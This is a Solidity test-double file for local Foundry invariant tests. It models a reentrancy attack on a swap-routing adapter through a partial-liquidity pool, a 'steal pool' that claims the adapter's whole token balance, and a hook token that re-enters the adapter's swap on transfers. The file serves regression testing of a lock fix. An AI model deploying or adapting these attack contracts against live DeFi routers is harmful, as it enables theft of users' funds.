// SPDX-License-Identifier: MIT
pragma solidity 0.8.27;

import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";

/// v5.7.5: test doubles that make the v5.7.3 adapter-lock bug class reachable by the settlement-aware campaign
/// (`test/foundry/V5SettlementInvariants.t.sol`). Local tests only.
///
/// The V572 attack needs two things the campaign's MockV4Pools never produce:
///   1. a PARTIAL first hop, so the adapter is still holding some of the caller's input (to be refunded at the end of
///      `swap`) while a later hop runs; and
///   2. a hook token in a later hop that re-enters `PoolRouteAdapter.swap` through a fake pool whose callback asks for
///      the adapter's whole input-token balance, i.e. that in-flight refund.
/// Everything here is outsider-controlled: an issuer's hook token, the issuer's fake pool, and genuine pools of a
/// deployer-listed factory that the same outsider provides liquidity to (a capped range = liquidity that runs out).

interface IV575SwapCallback {
    function uniswapV3SwapCallback(int256 a0, int256 a1, bytes calldata data) external;
}

interface IV575Adapter {
    function swap(address tokenIn, address tokenOut, uint256 amountIn, uint256 minOut, address[] calldata pools)
        external
        returns (uint256, uint256);
}

/// @notice A genuine (factory-listed) exact-input pool at a fixed price whose in-range liquidity can run out: when
///         `cap` > 0 a swap consumes at most `cap` input and returns the rest, as a v3 pool does when its last
///         initialized range is exhausted before the price limit. `price1e18` = token1 out per token0 in, x 1e18.
///         The cap and price are set by the pool's (outsider) LP, here: anyone.
contract V575CappedPool {
    address public immutable token0;
    address public immutable token1;
    address public immutable factory;
    int24 public immutable tickSpacing;
    uint256 public price1e18;
    uint256 public cap;
    bool internal _lock;

    constructor(address t0, address t1, int24 ts, uint256 p) {
        token0 = t0;
        token1 = t1;
        factory = msg.sender;
        tickSpacing = ts;
        price1e18 = p;
    }

    function setCap(uint256 c) external {
        cap = c;
    }

    function setPrice(uint256 p) external {
        price1e18 = p;
    }

    function quote(bool zeroForOne, uint256 amountIn) public view returns (uint256 used, uint256 out) {
        used = cap > 0 && amountIn > cap ? cap : amountIn;
        out = zeroForOne ? used * price1e18 / 1e18 : used * 1e18 / price1e18;
    }

    function swap(address recipient, bool zeroForOne, int256 amountSpecified, uint160, bytes calldata data)
        external
        returns (int256 a0, int256 a1)
    {
        require(!_lock, "LOK");
        require(amountSpecified > 0, "exact in only");
        _lock = true;
        (uint256 used, uint256 out) = quote(zeroForOne, uint256(amountSpecified));
        require(out > 0, "no liquidity");
        address tin = zeroForOne ? token0 : token1;
        IERC20(zeroForOne ? token1 : token0).transfer(recipient, out);
        (a0, a1) = zeroForOne ? (int256(used), -int256(out)) : (-int256(out), int256(used));
        uint256 b = IERC20(tin).balanceOf(address(this));
        IV575SwapCallback(msg.sender).uniswapV3SwapCallback(a0, a1, data);
        require(IERC20(tin).balanceOf(address(this)) >= b + used, "IIA");
        _lock = false;
    }
}

/// @notice Factory registry (Slipstream shape, kind 2) for V575CappedPools; listed by the deployer like any other.
contract V575CappedFactory {
    mapping(bytes32 => address) internal _p;

    function _k(address a, address b, int24 s) internal pure returns (bytes32) {
        (address x, address y) = a < b ? (a, b) : (b, a);
        return keccak256(abi.encode(x, y, s));
    }

    /// @param price1e18 token1 per token0 (sorted order), x 1e18
    function create(address a, address b, int24 ts, uint256 price1e18) external returns (address p) {
        (address t0, address t1) = a < b ? (a, b) : (b, a);
        require(_p[_k(t0, t1, ts)] == address(0), "exists");
        p = address(new V575CappedPool(t0, t1, ts, price1e18));
        _p[_k(t0, t1, ts)] = p;
    }

    function getPool(address a, address b, int24 ts) external view returns (address) {
        return _p[_k(a, b, ts)];
    }
}

/// @notice The issuer's fake pool (NOT genuine: the adapter itself never checks, only its callers do). On a nested
///         `swap` it asks the adapter's callback for the adapter's WHOLE `token0` balance and keeps it.
contract V575StealPool {
    address public immutable token0;
    address public immutable token1;
    address public immutable adapter;

    constructor(address t0, address t1, address a) {
        token0 = t0;
        token1 = t1;
        adapter = a;
    }

    function swap(address, bool, int256, uint160, bytes calldata data) external returns (int256, int256) {
        uint256 owe = IERC20(token0).balanceOf(adapter);
        IV575SwapCallback(adapter).uniswapV3SwapCallback(int256(owe), -1, data);
        return (int256(owe), -1);
    }
}

/// @notice An outsider issuer's hook token. When armed, every transfer OUT OF the adapter (the adapter paying a later
///         hop's pool in its callback) re-enters `adapter.swap(input, this, 1, 0, [stealPool])`. The attempt is wrapped
///         in try/catch, so with the v5.7.3 lock the nested call fails quietly and the outer route completes; without
///         it the steal pool takes whatever input the adapter is still holding for the outer caller.
contract V575HookToken is ERC20 {
    address public immutable adapter;
    address public input;
    address public stealPool;
    bool public armed;
    bool internal _inHook;
    uint256 public attempts;
    uint256 public nestedOk;

    constructor(address adapter_) ERC20("HOOK", "HOOK") {
        adapter = adapter_;
    }

    function mint(address to, uint256 a) external {
        _mint(to, a);
    }

    /// @notice The issuer arms the hook against `input_` (the token callers route in), via `stealPool_`.
    function arm(address input_, address stealPool_) external {
        input = input_;
        stealPool = stealPool_;
        armed = true;
        IERC20(input_).approve(adapter, type(uint256).max);
    }

    function _update(address from, address to, uint256 value) internal override {
        super._update(from, to, value);
        if (!armed || _inHook || from != adapter) return;
        _inHook = true;
        attempts++;
        address[] memory p = new address[](1);
        p[0] = stealPool;
        try IV575Adapter(adapter).swap(input, address(this), 1, 0, p) {
            nestedOk++;
        } catch {}
        _inHook = false;
    }
}
